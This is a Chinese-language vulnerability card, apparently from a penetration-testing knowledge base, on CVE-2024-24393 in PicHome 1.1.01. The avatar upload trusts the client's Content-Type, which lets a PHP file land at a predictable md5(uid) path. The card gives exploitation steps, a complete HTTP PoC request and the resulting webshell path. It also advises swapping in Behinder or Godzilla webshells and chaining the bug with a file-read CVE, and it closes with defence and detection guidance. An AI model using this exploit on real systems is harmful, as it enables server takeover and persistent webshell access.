---
id: web-generic-file-upload-pichome-avatar-uploading-mime-trust-md5uid-path
title: PicHome 头像上传只校验 $_FILES['type']：改 Content-Type 上传 .php，落地名 md5(uid) 可预测直接解析（CVE-2024-24393）
type: scenario
domain: web
path: web/generic/file-upload
technique: pichome-avatar-mime-trust-md5uid-php-upload
tags:
- php
- file-upload
- mime
- content-type
- webshell
- pichome
- cve-2024-24393
cve:
- CVE-2024-24393
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
affected_versions: 1.1.01
verification:
  verified_by: verifier-V1032
  verified_at: '2026-12-10T07:46:49+08:00'
  notes: '已对照原文与图03/04/05/06核对：dzz/index/index.php 上传分支 elseif($do==uploading) 中 $uid=getglobal(uid)，仅 preg_match(/(gif|jpe?g|png)$/i, $_FILES[file][type]) 与 size<1024*1024 校验，$type=pathinfo($files[name], PATHINFO_EXTENSION)、$imgpath=./data/avatar/.md5($uid)...$type、move_uploaded_file 后回显 path，均与卡片逐字一致；图05 改 filename=1.php + Content-Type: image/png 上传 <?php phpinfo();?> 成功，响应 {"path":".\data\avatar\c4ca4238a0b923820dcc509a6f75849b.php"} 即 md5(1)；图06 访问该文件显示 PHP 5.6.27（Windows Server 2008 R2，CGI/FastCGI），执行链完整。CVE-2024-24393 原文记录版本 1.1.01，affected_versions 设置正确。dedup 除自匹配外为 related（pigcms 0.9056、beescms 0.8869、dcr-cms 0.8685 等同类 Content-Type 信任上传卡）非 duplicate，本卡差异点（扩展名取自原始文件名+md5(uid) 可预测落地名+头像接口）成立，force 保留合理。未验证点：未实测目标。无 sources/source_url。'
url: /docs/web/generic/file-upload/web-generic-file-upload-pichome-avatar-uploading-mime-trust-md5uid-path/
draft: false
kb_aliases:
- CVE-2024-24393
- PicHome 文件上传
- 头像上传 getshell
- do=uploading
- $_FILES type 校验绕过
- md5(uid) 头像路径
---

## 一句话结论

PicHome 1.1.01 的个人头像上传接口 `index.php?mod=pichome&op=user&do=uploading` 只用 `preg_match('/(gif|jpe?g|png)$/i', $_FILES['file']['type'])` 校验客户端提交的 Content-Type，扩展名却取自原始文件名且无白名单，落地名固定为 `./data/avatar/md5(uid).<ext>`；任意登录用户把请求中的文件名改成 `1.php`、Content-Type 改成 `image/png`，即可把 PHP 代码写进 Web 可访问目录并直接执行（CVE-2024-24393）。

## 原理

- **校验对象错了**：`$_FILES['file']['type']` 来自 multipart 每个 part 的 `Content-Type` 头，完全由客户端控制，不是服务端对文件内容的识别结果；正则只要求该字符串以 `gif`/`jpeg`/`jpg`/`png` 结尾，`image/png` 天然通过。
- **扩展名未白名单**：代码用 `pathinfo($files['name'], PATHINFO_EXTENSION)` 从原始文件名取后缀并直接拼接保存；把 filename 写成 `1.php`，落地文件就是 `.php`。
- **落地路径可预测**：保存路径为 `./data/avatar/` + `md5($uid)` + `.` + `$type`。`$uid` 是当前登录用户 ID，普通用户注册后即可知（管理员通常为 1，`md5("1")=c4ca4238a0b923820dcc509a6f75849b`）；响应还会回显 `{"path": ".\data\avatar\...php"}`，即使不回显也能自行算出。
- **执行条件**：`data/avatar/` 位于 Web 根之下、由 Apache/PHP 解析（原文 phpinfo 显示 PHP 5.6.27 + Windows Server 2008 R2 CGI/FastCGI），访问落地 .php 即执行，从上传到 RCE 完整打通。
- 上传大小限制（<1MB）与类型正则都只约束请求元数据，不影响真实 PHP 内容落盘。

## 触发条件

- PicHome 1.1.01（CVE-2024-24393 标注版本）；
- 攻击者拥有任意可登录账号（头像上传在个人设置中，登录即用，无需管理员）；
- 上传目录 `data/avatar/` 可被 Web 访问且 PHP 解析，文件名/Content-Type 可由攻击者修改（Burp 改包）。

## 利用步骤

1. 注册/登录任意账号，进入"个人设置"页面，点击头像上传，Burp 拦截请求。
2. 请求行为 `POST /pichome/index.php?mod=pichome&op=user&do=uploading`；把 part 的 `filename` 改为 `1.php`，`Content-Type` 改为 `image/png`，内容替换为 `<?php phpinfo();?>`（<1MB）。
3. 发送后响应返回 `{"path":".\\data\\avatar\\c4ca4238a0b923820dcc509a6f75849b.php"}`；`c4ca4238a0b923820dcc509a6f75849b` 即 `md5(uid=1)`。
4. 浏览器访问 `/pichome/data/avatar/c4ca4238a0b923820dcc509a6f75849b.php`，phpinfo 正常输出，证明代码执行；随后换成一句话/冰蝎/Godzilla 载荷重新上传连接。

## PoC

```http
POST /pichome/index.php?mod=pichome&op=user&do=uploading HTTP/1.1
Host: target
Cookie: <任意登录用户会话>
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary

------WebKitFormBoundary
Content-Disposition: form-data; name="file"; filename="1.php"
Content-Type: image/png

<?php phpinfo();?>
------WebKitFormBoundary--
```

```text
响应: {"path":".\\data\\avatar\\c4ca4238a0b923820dcc509a6f75849b.php"}
访问: /pichome/data/avatar/c4ca4238a0b923820dcc509a6f75849b.php
（md5("1") = c4ca4238a0b923820dcc509a6f75849b，uid=1 时路径可离线预测）
```

## 变体与关联

- 通用原理见"后端仅信任 multipart Content-Type"卡；同类产品实例还有 beescms、dcr-cms 的内容类型信任上传卡，本卡差异点是扩展名取自原始文件名、落盘名由 `md5(uid)` 决定因而可预测。
- 若响应不回显路径，可直接用 `md5(uid)` 计算；若 uid 不可知，可从个人资料 API/页面拿到自己的 uid。
- 关联同产品任意文件读取（CVE-2025-1743，见同批文件读取卡）：先读配置拿管理员凭据再触发上传，可组合成无需普通账号的链。

## 检测与防御

- 防御：用 `finfo`/`getimagesize` 校验真实文件类型与内容；扩展名白名单 + 服务端随机重命名（不要把可预测的 `md5(uid)` 当文件名）；上传目录关闭脚本解析或独立存储域；头像接口限制为已认证用户且限制上传频率。
- 检测：`data/avatar/` 下出现 `.php` 等脚本后缀文件、`do=uploading` 请求中 filename 与 Content-Type 不一致（如 `1.php` + `image/png`）。
